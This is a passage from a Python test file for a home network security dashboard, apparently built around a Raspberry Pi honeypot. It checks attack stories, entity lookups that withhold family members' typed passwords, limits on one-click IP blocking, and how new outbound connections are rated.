        live.intel.db.execute("INSERT INTO knock (day, ip, proto, port, pkts) VALUES (?, ?, 'tcp', 443, 1)", (time.strftime("%Y-%m-%d"), knocker))
        live.intel.db.commit()
    live.ctx["family"] = [fam]
    live.ctx["ips"] = {"10.0.2.77": "樹莓派自己", "10.0.2.50": "客廳電視"}
    live.intel.lan_add([{"ip": "10.0.2.50", "kind": "login", "t": now - 30}, {"ip": "10.0.2.50", "kind": "login", "t": now - 20}, {"ip": "10.0.2.77", "kind": "login", "t": now - 20},
                        {"ip": "10.0.2.60", "kind": "request", "path": "/drill-abc", "t": now - 20}])
    ms = c.get("/api/stories").json()["stories"]
    hit = next(m for m in ms if "45.33.32.156" in m["ips"])
    assert hit["an"]["own"] == ["ASUS 路由器"] and hit["open"] and any("真的入口找你家有的設備" in w["text"] for w in hit["risk"]["why"])  # 第 13 個網址也看到了
    tv = next(m for m in ms if m["side"] == "in" and m["who"] == "客廳電視")
    assert tv["open"] and tv["risk"]["score"] >= 55 and "樹莓派上的誘餌" in tv["steps"][0]["text"] and not any(m["who"] in ("樹莓派", "10.0.2.60") for m in ms if m["side"] == "in")
    assert not any(fam in m["ips"] for m in ms)
    r = c.get(f"/api/entity?ip={fam}")
    assert r.status_code == 400 and "my-real-password" not in r.text  # 家人用過的位址：不給看它打過的字
    e = c.get(f"/api/entity?ip={BAD}").json()
    assert e["pairs"] == ["root / 123456"] and "very-old" not in json.dumps(e)  # 只看最近 14 天
    k = c.get(f"/api/entity?ip={knocker}").json()
    assert k["knock"] == [443] and not k["can_block"] and "假造" in k["block_note"]  # 只有敲門紀錄（來源可以假造）：不提供一鍵封鎖
    for ip in ("224.0.0.1", "192.88.99.1", "240.0.0.1"):
        assert not c.get(f"/api/entity?ip={ip}").json().get("can_block"), ip
    assert c.post("/api/routerfw/block", json={"net": "224.0.0.0/24"}).status_code == 400
    assert BAD in live.attackers(now) and "45.33.32.156" in live.attackers(now) and knocker not in live.attackers(now)  # 送過攻擊指令的也算「動手過」
    # 家庭中控連不上：用上次拿到的那一份，事件和分析照樣看得到
    from sechub.bridge import BridgeError

    def down(*a, **k):
        raise BridgeError("連不上家庭中控")
    monkeypatch.setattr(live.bridge, "raw", down)
    assert c.get("/api/stories").status_code == 200 and c.get("/api/analysis").status_code == 200 and c.get(f"/api/entity?ip={BAD}").status_code == 200


def test_story_list_keeps_inside_rows_when_outside_is_long(live, monkeypatch):
    def many(now=None, fresh=False):
        base = {"open": False, "closed": False, "level": "low", "title": "x", "result": "x", "steps": [], "t": 1, "last": 1, "risk": {"score": 1, "level": "low", "word": "低", "why": []}, "all_ips": []}
        return [{**base, "side": "out", "key": f"out:{i}", "who": str(i), "ips": []} for i in range(200)] + [{**base, "side": "in", "key": f"in:{i}", "who": str(i), "ips": []} for i in range(5)]
    monkeypatch.setattr(live, "stories", many)
    got = client(live).get("/api/stories").json()["stories"]
    assert sum(m["side"] == "in" for m in got) == 5 and sum(m["side"] == "out" for m in got) == 60  # 外面的再多，家裡的也不會被擠掉


def test_only_a_new_place_is_look_not_do():
    """只是連到新的地方（低風險）：看一下，不叫人斷網；有別的可疑動作才是要處理。"""
    new = ("澆水", st._step(NOW - 60, "機器的習慣", "第一次連到 x.example", "mid", sign="new_place"))
    m = next(m for m in st.build(world(inside=[new]), [], NOW) if m["who"] == "澆水")
    assert m["open"] and m["need"] == "look" and "斷網" not in m["result"]
    port = ("澆水", st._step(NOW - 50, "機器的習慣", "往外連 3333 埠", "high", sign="port"))
    m = next(m for m in st.build(world(inside=[new, port]), [], NOW) if m["who"] == "澆水")
    assert m["need"] == "do" and "斷網" in m["result"]
